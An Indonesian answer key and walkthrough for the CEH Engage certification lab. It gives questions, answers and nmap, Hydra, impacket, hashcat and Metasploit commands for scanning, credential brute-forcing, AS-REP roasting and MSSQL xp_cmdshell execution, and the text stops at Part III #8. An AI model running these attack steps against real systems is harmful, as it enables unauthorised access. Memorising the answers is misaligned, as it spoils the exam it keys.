# 🎯 CEH Engage — Open Book (Part I–IV)

Kisi-kisi lengkap lab **CEH Engage (EC-Council iLabs)** — 60 challenge. Tiap challenge memuat soal, jawaban, command/tahapan, dan penunjuk **di mana jawabannya dibaca** pada output.

> ⚠️ **Disclaimer:** hanya untuk latihan di lab resmi CEH Engage/iLabs dan keperluan mengajar. Jangan dipakai terhadap sistem yang bukan milik Anda atau tanpa izin.

**Status jawaban:** 🟢 pasti · 🟡 verifikasi (cek dulu) · ⚪ scan live (dibaca saat dijalankan).

**Dibuat oleh [azkakz] · © 2026 azkakz.**

## Daftar isi

- [Part I](#part-i) — Footprinting · Scanning · Enumeration · Vulnerability Analysis  
  <sub>🟢 9 · 🟡 2 · ⚪ 4</sub>
- [Part II](#part-ii) — System Hacking · Malware · Sniffing · Social Engineering · DoS  
  <sub>🟢 8 · 🟡 0 · ⚪ 7</sub>
- [Part III](#part-iii) — Session Hijacking · Evading IDS/Firewall/Honeypot · Hacking Web Server & App · SQL Injection  
  <sub>🟢 3 · 🟡 2 · ⚪ 10</sub>
- [Part IV](#part-iv) — Hacking Wireless · Mobile · IoT/OT · Cloud · Cryptography  
  <sub>🟢 4 · 🟡 1 · ⚪ 10</sub>

---

<a id="part-i"></a>

## Part I

*Footprinting · Scanning · Enumeration · Vulnerability Analysis*

| # | Topik | Status | Jawaban |
|:--:|---|:--:|---|
| 1 | Footprinting — DNSDumpster | 🟡 | xxxxx.ns.cloudflare.com |
| 2 | Host discovery — jumlah host hidup | 🟢 | 5 |
| 3 | Port scan + OS — mesin Linux port 22 | 🟢 | 192.168.10.111 |
| 4 | Enumerasi Domain Controller | 🟢 | 192.168.0.222 |
| 5 | NetBIOS_Domain_Name | 🟢 | SKILL.CEH |
| 6 | DNS_Tree_Name (intense scan) | 🟢 | SKILL.CEH.com |
| 7 | Versi OpenSSH yang vulnerable | 🟢 | 8.9p1 |
| 8 | OS host MySQL | 🟢 | Ubuntu |
| 9 | IP host MSSQL | ⚪ | host dengan 1433 open |
| 10 | DNS enumeration — name server | 🟢 | ns1.bluehost.com, ns2.bluehost.com |
| 11 | IP host SMTP | ⚪ | host dengan 25 open |
| 12 | SMB message signing required? | ⚪ | baca kata 'required' |
| 13 | CWE-276 | 🟢 | Incorrect Default Permissions |
| 14 | Vuln scan OpenVAS — QoD medium | ⚪ | baca kolom QoD |
| 15 | Vuln scan OpenVAS — FTP vulnerability | 🟡 | FTP Anonymous Cleartext Login |

### Part I · #1 — Footprinting — DNSDumpster  🟡

**Soal (EN):** Analyze the DNSDumpster report (Dumpster.xlsx) and determine the hostname associated with the IP address 173.245.59.176. (Format: aaaaa.aa.aaaaaaaaaa.aaa)

**Format:** `aaaaa.aa.aaaaaaaaaa.aaa` &nbsp;·&nbsp; **Jawaban:** **xxxxx.ns.cloudflare.com** (verifikasi)

> 🎯 **Cari di output:** Di Excel: baris hasil Ctrl+F; hostname ada di kolom KIRI IP (bagian DNS Servers / NS records).

> ℹ️ _Nameserver Cloudflare; 5 huruf depan dipastikan dari file._

- Di EH Workstation-1, buka C:\Users\Admin\Documents\Dumpster.xlsx.
- Ctrl+F → ketik 173.245.59.176.
- Ambil hostname di kolom sebelah (bagian NS records).

---

### Part I · #2 — Host discovery — jumlah host hidup  🟢

**Soal (EN):** Identify the number of live machines excluding the gateway in 192.168.10.0/24 subnet. (Format: N)

**Format:** `N` &nbsp;·&nbsp; **Jawaban:** **5**

> 🎯 **Cari di output:** Hitung baris 'Nmap scan report for 192.168.10.x'; baris akhir 'X hosts up'. Kurangi 1 (gateway .1).

```bash
nmap -sn 192.168.10.0/24 | grep "scan report"
```

- 6 host hidup − 1 gateway (192.168.10.1) = 5. Host: .101 .111 .121 .144 .222.
> ℹ️ _Kalau ICMP diblokir: nmap -sn -PE -PS21,22,80,135,139,443,445,3389 192.168.10.0/24_

---

### Part I · #3 — Port scan + OS — mesin Linux port 22  🟢

**Soal (EN):** Identify the IP address of a Linux-based machine with port 22 open in the target network 192.168.10.0/24. (Format: NNN.NNN.NN.NNN)

**Format:** `NNN.NNN.NN.NNN` &nbsp;·&nbsp; **Jawaban:** **192.168.10.111**

> 🎯 **Cari di output:** Lihat baris '22/tcp' kolom VERSION: yang 'OpenSSH ... Ubuntu' = Linux. IP-nya di baris 'Nmap scan report for <IP>' di atasnya.

```bash
nmap -p 22 -sV -O 192.168.10.101,111,121,144,222
```

- .101 = OpenSSH for_Windows (Windows, bukan jawaban). .111 = OpenSSH 8.9p1 Ubuntu (Linux = jawaban).

---

### Part I · #4 — Enumerasi Domain Controller  🟢

**Soal (EN):** Find the IP address of the Domain Controller machine in 192.168.0.0/24. (Format: NNN.NNN.N.NNN)

**Format:** `NNN.NNN.N.NNN` &nbsp;·&nbsp; **Jawaban:** **192.168.0.222**

> 🎯 **Cari di output:** Host yang barisnya menampilkan 88/tcp + 389/tcp + 3268/tcp open sekaligus. IP di 'Nmap scan report for <IP>'.

```bash
nmap -p 53,88,389,3268 --open 192.168.0.0/24
```

- Host yang membuka 88 (Kerberos) + 389 (LDAP) + 3268 (GC) = DC → 192.168.0.222 (www.cehorg.com).

---

### Part I · #5 — NetBIOS_Domain_Name  🟢

**Soal (EN):** Perform a host discovery scanning and identify the NetBIOS_Domain_Name of the host at 192.168.0.222. (Format: AAAAA.AAA)

**Format:** `AAAAA.AAA` &nbsp;·&nbsp; **Jawaban:** **SKILL.CEH**

> 🎯 **Cari di output:** Di blok '| rdp-ntlm-info:' baca baris 'NetBIOS_Domain_Name: ...'.

```bash
nmap -p 3389 --script rdp-ntlm-info 192.168.0.222
```

- Baca baris NetBIOS_Domain_Name (bisa juga smb-os-discovery di port 445).

---

### Part I · #6 — DNS_Tree_Name (intense scan)  🟢

**Soal (EN):** Perform an intense scan on 192.168.0.222 and find out the DNS_Tree_Name of the machine in the network. (Format: AAAAA.AAA.aaa)

**Format:** `AAAAA.AAA.aaa` &nbsp;·&nbsp; **Jawaban:** **SKILL.CEH.com**

> 🎯 **Cari di output:** Di blok '| rdp-ntlm-info:' baca baris 'DNS_Tree_Name: ...' (grep -A8 ntlm-info sudah menyaringnya).

```bash
nmap -T4 -A -v 192.168.0.222 | grep -i -A8 "ntlm-info"
```

- Baca baris DNS_Tree_Name di blok rdp-ntlm-info (port 3389).

---

### Part I · #7 — Versi OpenSSH yang vulnerable  🟢

**Soal (EN):** While performing a security assessment against the CEHORG network, one machine is running OpenSSH and is vulnerable. Identify the version of the OpenSSH running on the machine. Note: Target network 192.168.10.0/24. (Format: N.NaN)

**Format:** `N.NaN` &nbsp;·&nbsp; **Jawaban:** **8.9p1**

> 🎯 **Cari di output:** Baris '22/tcp' pada host .111, kolom VERSION: 'OpenSSH 8.9p1'. Ambil '8.9p1'.

```bash
nmap -p 22 -sV --open 192.168.10.0/24 | grep -E "report|22/tcp"
```

- 192.168.10.111 (Ubuntu) = OpenSSH 8.9p1.

---

### Part I · #8 — OS host MySQL  🟢

**Soal (EN):** A server hosting a website susceptible to blind SQL injection used MySQL as DBMS. Determine the machine OS that hosted the database. Note: Target network 172.30.10.0/24. (Format: Aaaaaa)

**Format:** `Aaaaaa` &nbsp;·&nbsp; **Jawaban:** **Ubuntu**

> 🎯 **Cari di output:** Baris 22/80/443 kolom VERSION yang menyebut '(Ubuntu)'. Host-nya 172.30.10.99.

```bash
nmap -p 3306 --open -sV 172.30.10.0/24
```

```bash
nmap -sV -p 22,80,443 172.30.10.99
```

- Host MySQL = 172.30.10.99. VERSION SSH/HTTP menyebut Ubuntu.

---

### Part I · #9 — IP host MSSQL  ⚪

**Soal (EN):** Perform an intense scan on target subnet 192.168.10.0/24 and determine the IP address of the machine hosting the MSSQL database service. (Format: NNN.NNN.NN.NNN)

**Format:** `NNN.NNN.NN.NNN` &nbsp;·&nbsp; **Jawaban:** _host dengan 1433 open_ (scan live)

> 🎯 **Cari di output:** Host yang barisnya '1433/tcp open ms-sql-s'. IP di 'Nmap scan report for <IP>' di atasnya.

```bash
nmap -p 1433 --open -sV 192.168.10.0/24
```

- Host dengan 1433/tcp open ms-sql-s = jawabannya.

---

### Part I · #10 — DNS enumeration — name server  🟢

**Soal (EN):** Perform a DNS enumeration on www.certifiedhacker.com and find out the name servers used by the domain. (Format: aaN.aaaaaaaa.aaa, aaN.aaaaaaaa.aaa)

**Format:** `aaN.aaaaaaaa.aaa, aaN.aaaaaaaa.aaa` &nbsp;·&nbsp; **Jawaban:** **ns1.bluehost.com, ns2.bluehost.com**

> 🎯 **Cari di output:** Baris 'nameserver = ...' (nslookup) atau baris record NS (dig +short).

```bash
nslookup -type=ns certifiedhacker.com
```

> ℹ️ _Alternatif: dig ns certifiedhacker.com +short  /  host -t ns certifiedhacker.com_

---

### Part I · #11 — IP host SMTP  ⚪

**Soal (EN):** Find the IP address of the machine running SMTP service on the 172.30.10.0/24 network. (Format: NNN.NN.NN.NNN)

**Format:** `NNN.NN.NN.NNN` &nbsp;·&nbsp; **Jawaban:** _host dengan 25 open_ (scan live)

> 🎯 **Cari di output:** Host yang barisnya '25/tcp open smtp'. IP di 'Nmap scan report for <IP>'.

```bash
nmap -p 25,465,587 --open -sV 172.30.10.0/24
```

- Host dengan 25/tcp open smtp = jawabannya. Kalau tak muncul tambah -Pn.

---

### Part I · #12 — SMB message signing required?  ⚪

**Soal (EN):** Perform an SMB Enumeration on 172.30.10.200 and check whether the Message signing feature is required. Give your response as Yes/No.

**Format:** `Yes/No` &nbsp;·&nbsp; **Jawaban:** _baca kata 'required'_ (scan live)

> 🎯 **Cari di output:** Di blok 'smb2-security-mode' baca kalimatnya: 'enabled and required' = Yes; 'enabled but not required' = No.

```bash
nmap -p 445 --script smb2-security-mode,smb-security-mode 172.30.10.200
```

- 'enabled and required' → Yes.  'enabled but not required' → No.

---

### Part I · #13 — CWE-276  🟢

**Soal (EN):** Conduct a Common Weakness Enumeration on the Weakness ID 276 and identify the name associated with the ID. (Format: Aaaaaaaaa Aaaaaaa Aaaaaaaaaaa)

**Format:** `Aaaaaaaaa Aaaaaaa Aaaaaaaaaaa` &nbsp;·&nbsp; **Jawaban:** **Incorrect Default Permissions**

> 🎯 **Cari di output:** Di cwe.mitre.org halaman CWE-276: judul di sebelah 'CWE-276:' (field Name).

- Buka cwe.mitre.org → cari CWE-276 → Incorrect Default Permissions.

---

### Part I · #14 — Vuln scan OpenVAS — QoD medium  ⚪

**Soal (EN):** Perform vulnerability scanning for the Linux host in the 192.168.10.0/24 network using OpenVAS and find the QoD percentage of vulnerability with severity level as medium. (Format: NN)

**Format:** `NN` &nbsp;·&nbsp; **Jawaban:** _baca kolom QoD_ (scan live)

> 🎯 **Cari di output:** Di tabel Scans → Results: baris dengan Severity 'Medium' (bar oranye) → kolom 'QoD'. Ketik angkanya tanpa %.

- Start OpenVAS → buka https://127.0.0.1:9392 (sudo gvm-start kalau belum hidup).
- Scans → Tasks → Task Wizard → target 192.168.10.111 → Start Scan, tunggu Done.
- Scans → Results → baris Severity=Medium → baca kolom QoD (mis. 80). Ketik tanpa %.

---

### Part I · #15 — Vuln scan OpenVAS — FTP vulnerability  🟡

**Soal (EN):** Perform a vulnerability scan on the host at 192.168.10.144 using OpenVAS and identify any FTP-related vulnerability. (Format: AAA Aaaaaaaaa Aaaaaaaaa Aaaaa)

**Format:** `AAA Aaaaaaaaa Aaaaaaaaa Aaaaa` &nbsp;·&nbsp; **Jawaban:** **FTP Anonymous Cleartext Login** (verifikasi)

> 🎯 **Cari di output:** Setelah filter ftp di Results: kolom 'Vulnerability' pada baris yang Location-nya '21/tcp'.

> ℹ️ _Pola FTP + 9 + 9 + 5 huruf. Konfirmasi nama persis dari kolom Vulnerability._

- Scans → Tasks → Task Wizard → target 192.168.10.144 → Start Scan, tunggu Done.
- Scans → Results → filter ketik ftp (atau port=21) → baca kolom Vulnerability pada baris port 21/tcp.

---

<a id="part-ii"></a>

## Part II

*System Hacking · Malware · Sniffing · Social Engineering · DoS*

| # | Topik | Status | Jawaban |
|:--:|---|:--:|---|
| 1 | Brute-force FTP user nick → vendor homepage | 🟢 | https://www.crushftp.com/ |
| 2 | Sniffing kredensial moviescope (pcap) | 🟢 | kety/apple |
| 3 | Protokol UDP flood | 🟢 | Quake Network Protocol |
| 4 | IP penyerang DDoS via UDP | 🟢 | 192.168.10.144 |
| 5 | IP penyerang layanan RPC | 🟢 | 172.30.10.99 |
| 6 | IP penyerang (laporan Anti-DDoS Guardian) | 🟢 | 192.168.10.222 |
| 7 | AS-REP roasting | 🟢 | c3ll0@123 (user Joshua) |
| 8 | Eksploit MSSQL → ukuran MSS.txt | 🟢 | 7 |
| 9 | Crack RDP user Maurice | ⚪ | baca hasil hydra |
| 10 | SHA-256 Tools.rar (4 digit akhir) | ⚪ | 4 karakter terakhir hash |
| 11 | Parent PID H3ll0.exe (Procmon) | ⚪ | Event Properties → Process → Parent PID |
| 12 | Entropy Tornado.elf | ⚪ | Entropy = X.XX |
| 13 | IP layanan rpcap | ⚪ | host dengan 2002 open |
| 14 | Steghide stealth.jpeg | ⚪ | isi file hasil ekstrak |
| 15 | searchsploit AirDrop 2.0 | ⚪ | kolom Path baris AirDrop 2.0 |

### Part II · #1 — Brute-force FTP user nick → vendor homepage  🟢

**Soal (EN):** Perform brute-force attack on a linux machine from 192.168.10.0/24 subnet and crack the FTP credentials of user nick. An exploitation information file is saved in the home directory of the FTP server. Determine the Vendor homepage of the FTP vulnerability specified in the file. (Format: aaaaa://aaa.aaaaaaaa.aaa/)

**Format:** `aaaaa://aaa.aaaaaaaa.aaa/` &nbsp;·&nbsp; **Jawaban:** **https://www.crushftp.com/**

> 🎯 **Cari di output:** Password nick: baris hijau Hydra '[21][ftp] ... login: nick password: ...'. Jawaban: di 52012.py baris 'Vendor Homepage: https://...'.

```bash
nmap -p 21 --open -sV 192.168.10.0/24
hydra -l nick -P ~/rockyou.txt ftp://<IP>
ftp <IP>            # login: nick / <password hydra>
get 52012.py
bye
cat 52012.py        # baca header
```

- 52012.py = Exploit-DB CrushFTP Directory Traversal → 'Vendor Homepage: https://www.crushftp.com/'.

---

### Part II · #2 — Sniffing kredensial moviescope (pcap)  🟢

**Soal (EN):** An intruder performed network sniffing and obtained login credentials for moviescope.com using remote packet capture in wireshark. Analyse the Mscredremote.pcapng file in Downloads folder of EH Workstation-1 and determine the credentials obtained. (Format: aaaa/aaaaa)

**Format:** `aaaa/aaaaa` &nbsp;·&nbsp; **Jawaban:** **kety/apple**

> 🎯 **Cari di output:** Di HTTP Stream cari baris 'username=...&password=...' (teks yang dikirim client).

- Wireshark → filter: http.request.method == "POST"
- Klik kanan → Follow → HTTP Stream → baca username=...&password=...

---

### Part II · #3 — Protokol UDP flood  🟢

**Soal (EN):** Analyse a packet capture file ServerDoS.pcapng in Downloads folder of EH Workstation-2. Determine the UDP based application layer protocol which attacker employed to flood the machine. Note: Check for target Destination port. (Format: Aaaaa Aaaaaaa Aaaaaaaa)

**Format:** `Aaaaa Aaaaaaa Aaaaaaaa` &nbsp;·&nbsp; **Jawaban:** **Quake Network Protocol**

> 🎯 **Cari di output:** Statistics → Conversations → UDP: kolom 'Port B' (tujuan) yang paketnya ribuan = 26000 (Quake).

- Wireshark → Statistics → Conversations → UDP → Destination Port yang dibanjiri = 26000 (port default Quake).

---

### Part II · #4 — IP penyerang DDoS via UDP  🟢

**Soal (EN):** A severe DDoS attack degraded a ubuntu server in the SKILL.CEH network. Analyse DD_attack.pcapng in Documents folder of EH workstation-2 and determine the IP address of the attacker trying to attack the target server through UDP. (Format: NNN.NNN.NN.NNN)

**Format:** `NNN.NNN.NN.NNN` &nbsp;·&nbsp; **Jawaban:** **192.168.10.144**

> 🎯 **Cari di output:** Conversations → UDP, setelah klik kolom 'Packets' (sort): 'Address A' di baris paling atas.

- Wireshark → filter udp → Statistics → Conversations → UDP → sort Packets → Address A terbanyak = 192.168.10.144.

---

### Part II · #5 — IP penyerang layanan RPC  🟢

**Soal (EN):** Analyse PyD_attack.pcapng in Downloads folder of EH Workstation-2. Determine the attacker IP machine which is targeting the RPC service of the target machine. (Format: NNN.NN.NN.NN)

**Format:** `NNN.NN.NN.NN` &nbsp;·&nbsp; **Jawaban:** **172.30.10.99**

> 🎯 **Cari di output:** Conversations: cari yang 'Port B' = 135/111 dgn paket terbanyak → 'Address A' = penyerang.

- Wireshark → filter tcp.port==135 || udp.port==135 || tcp.port==111 → Conversations → sumber flood RPC = 172.30.10.99.

---

### Part II · #6 — IP penyerang (laporan Anti-DDoS Guardian)  🟢

**Soal (EN):** An incident handler provided a DDoS report using Anti-DDoS Guardian tool stored in C:\Users\Admin\Documents\Anti-DDoS of EH Workstation-1. Determine the attacker IP which has transmitted more number of packets to the target machine. (Format: NNN.NNN.NN.NNN)

**Format:** `NNN.NNN.NN.NNN` &nbsp;·&nbsp; **Jawaban:** **192.168.10.222**

> 🎯 **Cari di output:** Di Excel: setelah sort kolom Packets terbesar, lihat kolom 'Remote IP' baris teratas.

- Buka report export.txt di Excel (delimiter Space/Tab) atau aplikasi Anti-DDoS Guardian.
- Target (Local IP) = 192.168.10.144. Sort kolom Packets terbesar → Remote IP teratas = 192.168.10.222.

---

### Part II · #7 — AS-REP roasting  🟢

**Soal (EN):** Analyse the domain controller and perform AS-REP roasting attack on the user accounts and determine the password of the vulnerable user whose credentials are obtained. Note: use users.txt and rockyou.txt. (Format: aNaaN*NNN)

**Format:** `aNaaN*NNN` &nbsp;·&nbsp; **Jawaban:** **c3ll0@123 (user Joshua)**

> 🎯 **Cari di output:** Di output 'hashcat --show': teks setelah tanda ':' PALING AKHIR = password. User ada di awal hash ('$krb5asrep$...@...').

```bash
impacket-GetNPUsers SKILL.CEH/ -dc-ip 192.168.0.222 -usersfile users.txt -no-pass -format hashcat -outputfile asrep_hashes.txt
cat asrep_hashes.txt
hashcat -m 18200 asrep_hashes.txt rockyou.txt
hashcat -m 18200 asrep_hashes.txt --show
```

> ℹ️ _Alternatif crack: john --format=krb5asrep --wordlist=rockyou.txt asrep_hashes.txt_

---

### Part II · #8 — Eksploit MSSQL → ukuran MSS.txt  🟢

**Soal (EN):** A client machine under the target domain controller has a misconfigured SQL server vulnerability. Exploit it, retrieve the MSS.txt file in the Public Downloads folder on the client machine and determine its size in bytes. (Format: N)

**Format:** `N` &nbsp;·&nbsp; **Jawaban:** **7**

> 🎯 **Cari di output:** Metasploit: baris '[+] ... Login Successful: ...\user:pass'. Ukuran: output dir → baris '1 File(s) 7 bytes' (angka sebelum 'bytes').

```bash
nmap -p 1433 --open 192.168.10.0/24 192.168.0.0/24
msfconsole -q
  use auxiliary/scanner/mssql/mssql_login
  set RHOSTS 192.168.10.144
  set USER_FILE /home/attacker/users.txt
  set PASS_FILE /home/attacker/rockyou.txt
  set VERBOSE false
  run
  exit
impacket-mssqlclient Server_mssrv:Spidy@192.168.10.144
  enable_xp_cmdshell
  xp_cmdshell dir "C:\Users\Public\Downloads\MSS.txt"
```

- Kredensial lemah: Server_mssrv / Spidy. Output dir → MSS.txt = 7 bytes.

---

### Part II · #9 — Crack RDP user Maurice  ⚪

**Soal (EN):** Crack RDP credentials of user Maurice from the target subnet 192.168.10.0/24 and determine the password. Note: use users.txt and rockyou.txt. (Format: Aaaaaaa@NNNN)

**Format:** `Aaaaaaa@NNNN` &nbsp;·&nbsp; **Jawaban:** _baca hasil hydra_ (scan live)

> 🎯 **Cari di output:** Baris hijau Hydra: '[3389][rdp] host: ... login: Maurice password: ...' → ambil setelah 'password:'.

```bash
nmap -p 3389 --open 192.168.10.0/24
hydra -l Maurice -P ~/rockyou.txt rdp://<IP>
```

- Password muncul di baris [3389][rdp] ... login: Maurice password: ...

---

### Part II · #10 — SHA-256 Tools.rar (4 digit akhir)  ⚪

**Soal (EN):** Perform malware scanning on a file Tools.rar in Downloads folder of EH workstation-2 and determine the last four digits of the file's SHA-256 hash value. (Format: aNNN)

**Format:** `aNNN` &nbsp;·&nbsp; **Jawaban:** _4 karakter terakhir hash_ (scan live)

> 🎯 **Cari di output:** Output Get-FileHash: kolom 'Hash' → ambil 4 karakter PALING AKHIR.

```powershell
Get-FileHash "$env:USERPROFILE\Downloads\Tools.rar" -Algorithm SHA256
```

> ℹ️ _Alternatif: certutil -hashfile Tools.rar SHA256  /  (Parrot) sha256sum Tools.rar_

---

### Part II · #11 — Parent PID H3ll0.exe (Procmon)  ⚪

**Soal (EN):** Monitor a suspicious process whose log file Logfile.PML is saved in Pictures folder of EH Workstation-2. Determine the Parent PID of the malicious file H3ll0.exe process. (Format: NNNN)

**Format:** `NNNN` &nbsp;·&nbsp; **Jawaban:** _Event Properties → Process → Parent PID_ (scan live)

> 🎯 **Cari di output:** Double-click salah satu event H3ll0.exe → Event Properties → tab 'Process' → baris 'Parent PID:'.

- Buka Logfile.PML di Process Monitor.
- Filter → Process Name is H3ll0.exe → Add → OK.
- Klik event → Event Properties → tab Process → baca Parent PID.

---

### Part II · #12 — Entropy Tornado.elf  ⚪

**Soal (EN):** Analyze the ELF executable file Tornado.elf in the Downloads folder of EH Workstation-2. Determine the entropy value of the file up to two decimal places. (Format: N*NN)

**Format:** `N*NN` &nbsp;·&nbsp; **Jawaban:** _Entropy = X.XX_ (scan live)

> 🎯 **Cari di output:** Output ent: baris 'Entropy = X.XX bits per byte' → ambil angka X.XX.

```bash
ent Tornado.elf
```

> ℹ️ _GUI: buka di Detect It Easy (DIE) → tombol Entropy. (* = titik desimal.)_

---

### Part II · #13 — IP layanan rpcap  ⚪

**Soal (EN):** Scan the target subnets to identify the remote packet capture feature enabled to analyse traffic remotely. Determine the IP address using rpcap service. (Format: NNN.NNN.NN.NNN)

**Format:** `NNN.NNN.NN.NNN` &nbsp;·&nbsp; **Jawaban:** _host dengan 2002 open_ (scan live)

> 🎯 **Cari di output:** Host yang barisnya '2002/tcp open'. IP di 'Nmap scan report for <IP>' di atasnya.

```bash
nmap -p 2002 --open -sV 192.168.10.0/24 192.168.0.0/24 172.30.10.0/24
```

- rpcapd default di port 2002. Host dengan 2002/tcp open = jawabannya.

---

### Part II · #14 — Steghide stealth.jpeg  ⚪

**Soal (EN):** Confidential data is sniffed and encrypted in an image file stealth.jpeg stored in Desktop of EH Workstation-2. Extract the hidden data using steghide tool and determine the tender quotation value. (Use azerty@123 for passphrase) (Format: NNNNNNN)

**Format:** `NNNNNNN` &nbsp;·&nbsp; **Jawaban:** _isi file hasil ekstrak_ (scan live)

> 🎯 **Cari di output:** steghide mencetak 'wrote extracted data to "<namafile>"'. Buka file itu → angka 7 digit.

```bash
steghide extract -sf stealth.jpeg -p azerty@123
cat <file-hasil-ekstrak>
```

- File hasil ekstrak berisi nilai tender quotation (7 digit).

---

### Part II · #15 — searchsploit AirDrop 2.0  ⚪

**Soal (EN):** Perform vulnerability search using searchsploit tool and determine the path of AirDrop 2.0 vulnerability. (Format: aaaaaaa/aaa/NNNNN.a)

**Format:** `aaaaaaa/aaa/NNNNN.a` &nbsp;·&nbsp; **Jawaban:** _kolom Path baris AirDrop 2.0_ (scan live)

> 🎯 **Cari di output:** Di tabel searchsploit: kolom KANAN 'Path' pada baris yang judulnya 'AirDrop 2.0'.

```bash
searchsploit airdrop
```

- Ketik path persis dari kolom Path. Lihat isinya: searchsploit -x <path>.

---

<a id="part-iii"></a>

## Part III

*Session Hijacking · Evading IDS/Firewall/Honeypot · Hacking Web Server & App · SQL Injection*

| # | Topik | Status | Jawaban |
|:--:|---|:--:|---|
| 1 | IP korban session hijacking | ⚪ | host yang sesinya dibajak |
| 2 | Kredensial login HTTP | ⚪ | dari HTTP Stream |
| 3 | IP penyerang (honeypot cowrie) | ⚪ | dari log 'New connection' |
| 4 | Teknologi web server certifiedhacker.com | 🟡 | Apache |
| 5 | Crack SSH user martin → baca $ollers.txt | ⚪ | isi $ollers.txt |
| 6 | Crack FTP nick → ID domain | ⚪ | ID domain di w_domain.txt |
| 7 | Service JSP/Servlet di port 8080 | 🟢 | Apache Tomcat/Coyote JSP engine 1.1 |
| 8 | Meta-Author website (via SMB) | ⚪ | meta name=author website highlighted |
| 9 | Kategori CVE tertua (goodshopping.com) | 🟡 | Cross-Site Scripting (XSS) |
| 10 | Security policy yang hilang (XSS & SQLi) | 🟢 | Content Security Policy |
| 11 | Jumlah directory listing (w_report.pdf) | ⚪ | hitung di PDF |
| 12 | Bruteforce user adam (www.cehorg.com) | ⚪ | dari hydra |
| 13 | Jumlah kategori risiko (HTML report) | ⚪ | hitung kategori severity |
| 14 | Jumlah user di database (SQL Injection) | ⚪ | hitung baris tabel user |
| 15 | WASC ID untuk SQL Injection | 🟢 | 19 |

### Part III · #1 — IP korban session hijacking  ⚪

**Soal (EN):** An attacker tried session hijacking on a machine from 172.30.10.0/24 subnet. A packet capture file $_Jack.pcapng obtained from the victim machine is stored in Documents folder of EH Workstation-1. Analyse it and determine the IP of the victim machine targeted by the attacker. (Format: NNN.NN.NN.NNN)

**Format:** `NNN.NN.NN.NNN` &nbsp;·&nbsp; **Jawaban:** _host yang sesinya dibajak_ (scan live)

> 🎯 **Cari di output:** Conversations → TCP: sesi dgn anomali/paket terbanyak. Korban = sisi server (tujuan sesi) → 'Address B'.

- Wireshark → Statistics → Conversations → TCP → cari sesi yang dibajak (reset/duplikasi seq).
- Follow → TCP Stream. Korban = host yang sesinya diambil alih.

---

### Part III · #2 — Kredensial login HTTP  ⚪

**Soal (EN):** An attacker intercepted a login session by intercepting the http traffic. The traffic is stored in Downloads folder of EH Workstation-1 as Intercep_$niffer.pcapng. Analyse the pcap file and determine the credentials captured by the attacker. (Format: aaa/aaaa)

**Format:** `aaa/aaaa` &nbsp;·&nbsp; **Jawaban:** _dari HTTP Stream_ (scan live)

> 🎯 **Cari di output:** Di HTTP Stream: baris 'username=...&password=...' (bagian yang dikirim client).

- Wireshark → filter http.request.method == "POST" → Follow → HTTP Stream → baca username=...&password=...

---

### Part III · #3 — IP penyerang (honeypot cowrie)  ⚪

**Soal (EN):** A honeypot has been set up on a machine within 192.168.10.0/24. Analyze the honeypot log file cowrie.log in the Downloads folder of EH Workstation-2 and determine the attacker IP trying to access the target machine. (Format: NNN*NN*NN*NN)

**Format:** `NNN*NN*NN*NN` &nbsp;·&nbsp; **Jawaban:** _dari log 'New connection'_ (scan live)

> 🎯 **Cari di output:** Baris 'New connection: <IP>:port' yang IP-nya paling sering muncul = penyerang.

```bash
grep -i "New connection" cowrie.log | head
```

- cowrie mencatat 'New connection: <IP>:port'. IP yang paling sering mencoba = penyerang.

---

### Part III · #4 — Teknologi web server certifiedhacker.com  🟡

**Soal (EN):** Conduct a footprinting analysis on the target website www.certifiedhacker.com to identify the web server technology used by the site. (Format: Aaaaaa)

**Format:** `Aaaaaa` &nbsp;·&nbsp; **Jawaban:** **Apache** (verifikasi)

> 🎯 **Cari di output:** Baris header 'Server:' (curl -I) atau field 'HTTPServer' di output whatweb.

```bash
whatweb www.certifiedhacker.com
curl -I http://www.certifiedhacker.com
```

- Lihat header Server: pada respons. Format 6 huruf → Apache. Pastikan dari header.

---

### Part III · #5 — Crack SSH user martin → baca $ollers.txt  ⚪

**Soal (EN):** Martin is suspected of illegal crypto activities; he stored his crypto account password in a file named $ollers.txt. Crack the SSH credentials for Martin's machine within 192.168.10.0/24 and retrieve the password from the $ollers.txt file. (Hint: Search in the folders present on the Desktop) (Format: aNaa**NNNNNAA*)

**Format:** `aNaa**NNNNNAA*` &nbsp;·&nbsp; **Jawaban:** _isi $ollers.txt_ (scan live)

> 🎯 **Cari di output:** Hydra: baris '[22][ssh] ... password:' = login SSH. Jawaban = isi file $ollers.txt (cat).

```bash
nmap -p 22 --open 192.168.10.0/24
hydra -l martin -P ~/rockyou.txt ssh://<IP>
ssh martin@<IP>
find ~/Desktop -iname '$ollers.txt'
cat '<path>/$ollers.txt'
```

> ℹ️ _Nama file diawali $ → apit tanda kutip tunggal '...'._

---

### Part III · #6 — Crack FTP nick → ID domain  ⚪

**Soal (EN):** Attackers stored the details of a vulnerable website on a machine within 192.168.10.0/24. Crack the FTP credentials of user nick and determine the ID of the domain. The information is stored in the w_domain.txt file. (Format: NNNNNNNNNN)

**Format:** `NNNNNNNNNN` &nbsp;·&nbsp; **Jawaban:** _ID domain di w_domain.txt_ (scan live)

> 🎯 **Cari di output:** Hydra: baris '[21][ftp] ... password:' = login. Jawaban = angka 10 digit di dalam w_domain.txt.

```bash
nmap -p 21 --open 192.168.10.0/24
hydra -l nick -P ~/rockyou.txt ftp://<IP>
ftp <IP>
get w_domain.txt
bye
cat w_domain.txt
```

- Cari ID domain (10 digit) di dalam file.

---

### Part III · #7 — Service JSP/Servlet di port 8080  🟢

**Soal (EN):** You identified a vulnerable web application running on a Linux server at port 8080. Based on the service detected, identify which service is most likely responsible for hosting JSP/Servlet web applications on this host. (Format: Aaaaaa*Aaaaaa*Aaaaaa*AAA*aaaaaa*N*N)

**Format:** `Aaaaaa*Aaaaaa*Aaaaaa*AAA*aaaaaa*N*N` &nbsp;·&nbsp; **Jawaban:** **Apache Tomcat/Coyote JSP engine 1.1**

> 🎯 **Cari di output:** Baris '8080/tcp' kolom VERSION: 'Apache Tomcat/Coyote JSP engine 1.1'. Ketik persis.

```bash
nmap -sV -p 8080 <IP>
```

- Banner -sV untuk JSP/Servlet di Tomcat = Apache Tomcat/Coyote JSP engine 1.1.

---

### Part III · #8 — Meta-Author website (via SMB)  ⚪

**Soal (EN):** A list of websites is stored in the webpent.txt file on the target machine 192.168.10.101. Find the Meta-Author of the website that is highlighted in the list. (Hint: Use SMB service) (Format: AA-Aaaaaaa)

**Format:** `AA-Aaaaaaa` &nbsp;·&nbsp; **Jawaban:** _meta name=author website highlighted_ (scan live)

> 🎯 **Cari di output:** Output curl|grep: nilai di dalam content="..." pada <meta name="author">.

